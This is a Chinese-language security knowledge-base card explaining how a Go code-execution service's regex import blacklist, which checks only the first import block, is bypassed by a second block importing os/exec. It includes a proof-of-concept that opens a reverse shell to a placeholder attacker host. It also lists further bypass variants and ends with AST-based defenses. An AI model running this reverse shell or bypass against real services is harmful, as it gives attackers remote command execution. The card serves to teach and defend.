---
id: web-golang-eval-import-blacklist-first-block-bypass
title: Go 在线代码执行服务 import 黑名单只检查第一个 import 块：双 import 块把 os/exec 放进第二块绕过过滤并 go run 执行
type: scenario
domain: web
path: web/golang
technique: go-multi-import-block-blacklist-bypass
tags:
- go
- golang
- code-execution
- sandbox-escape
- blacklist-bypass
- import
- regex
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1070
  verified_at: '2026-12-11T18:01:56+08:00'
  notes: 已对照原文及img08/img09核对；containsBannedPackages正则(?i)import\s*\((?s:.*?)\)+FindStringSubmatch只检第一块+strings.Contains(os/exec)与截图一致；双import块绕过与原文payload一致，卡片已脱敏攻击者IP/端口并移除真实flag等敏感值，无来源泄漏
url: /docs/web/golang/web-golang-eval-import-blacklist-first-block-bypass/
draft: false
kb_aliases:
- Go go run 沙箱 import 绕过
- import 正则只匹配第一个块
- 双 import 块绕过黑名单
- Go 代码执行服务逃逸
- os/exec 黑名单绕过
---

## 一句话结论

Go 在线代码执行服务（把用户提交的源码写入临时文件后 `go run`）在做 import 黑名单时用正则 `(?i)import\s*\((?s:.*?)\)` 配合 `FindStringSubmatch`，只取出并检查第一个 import 块；攻击者在后面再写一个 `import ("os/exec")` 块，把危险包放进第二块即可绕过检查，`go run` 仍会编译全部 import 声明，执行任意命令（如反弹 shell）。

## 原理

- **过滤实现**：`containsBannedPackages(code)` 编译正则 `(?i)import\s*\((?s:.*?)\)`，用 `FindStringSubmatch` 拿到第一个匹配（即第一个 `import ( ... )` 块），再 `strings.Contains(matches[0], "os/exec")` 判断。检查范围只有第一个块。
- **Go 语法允许重复 import 声明**：一个源文件可以有多个 `import (...)` 块，编译器会把它们合并处理；第一块只写 `"fmt"` 通过检查，第二块写 `"os/exec"` 完全不被检查。
- **执行侧无沙箱**：服务把提交的代码写入 `goeval-*.go` 后 `exec.Command("go","run",file).CombinedOutput()`，以服务进程权限编译执行，无 seccomp/容器/网络限制；只要代码能编译，`exec.Command("/bin/bash","-c",...)` 即可拿到 shell。
- **同类绕过面**：无括号的单行 `import "os/exec"` 不匹配要求 `import\s*\(` 的正则，同样会漏检；点导入/别名导入、把危险调用放入 `init()`、用 `os.StartProcess`/`syscall` 等不含 `os/exec` 字样的包也可绕开基于关键字的检查。文本正则无法正确解析 Go 语法，是这类实现的共同根因。

## 触发条件

- 存在接受用户 Go 源码并 `go run`/`go build` 执行的接口（常见于后台/管理员功能、在线评测）；
- import 黑名单基于文本正则，且只检查首个匹配/单行/特定关键字（如仅 `os/exec`）；
- 目标环境装有 Go 工具链，执行进程权限可运行 shell、可出网（或可用其它外带通道）。

## 利用步骤

1. 构造源码：第一个 `import ( "fmt" )` 块保持干净，再追加第二个 `import ( "os/exec" )` 块。
2. 在 `main()` 中用 `exec.Command("/bin/bash","-c","bash -i >& /dev/tcp/<ip>/<port> 0>&1")` 反弹 shell，`CombinedOutput` 触发执行。
3. 提交到代码执行接口；过滤器只检查第一个块并放行，服务写入临时文件执行 `go run`。
4. 在监听端接收反弹 shell，后续可继续主机信息收集/提权。

## PoC

```go
package main

import (
    "fmt"
)

import (
    "os/exec"
)

func main() {
    cmd := exec.Command("/bin/bash", "-c", "bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1")
    out, err := cmd.CombinedOutput()
    fmt.Println(string(out), err)
}
```

## 变体与关联

- 关联：[[web-golang-go-template-funcmap-exec-b64decode-rce]]（Go 模板 funcMap 暴露 exec 后用 B64 包裹绕过输入过滤）、[[web-golang-build-env-cc-injection-command-exec]]（Go 编译服务环境变量注入 CC 编译期执行）。
- 变体：单行无括号 import；import 别名/点导入；在第二块 import `os` 后用 `os.StartProcess`、`syscall.Exec` 避开 `os/exec` 关键字；把危险逻辑放入 `init()` 或包级变量初始化。
- 防御绕过点：任何基于字符串/正则的 import 检查都不可靠，必须用 `go/parser`+`go/ast` 解析所有 `ImportSpec` 做白名单。

## 检测与防御

- 用 `go/parser.ParseFile` + `ast.Inspect` 遍历全部 `ImportSpec`，按白名单校验包路径；不要用正则；
- 在线代码执行应放在隔离沙箱（容器/namespace、无网络、只读文件系统、低权限用户、资源限额），或直接移除该功能；
- 监控 `go run` 子进程与临时 `goeval-*.go` 文件的创建；限制服务账号网络出口与 shell 使用；
- 对提交内容做危险 API 的 AST 级检测（os/exec、os.StartProcess、syscall、net 等），而非关键字。
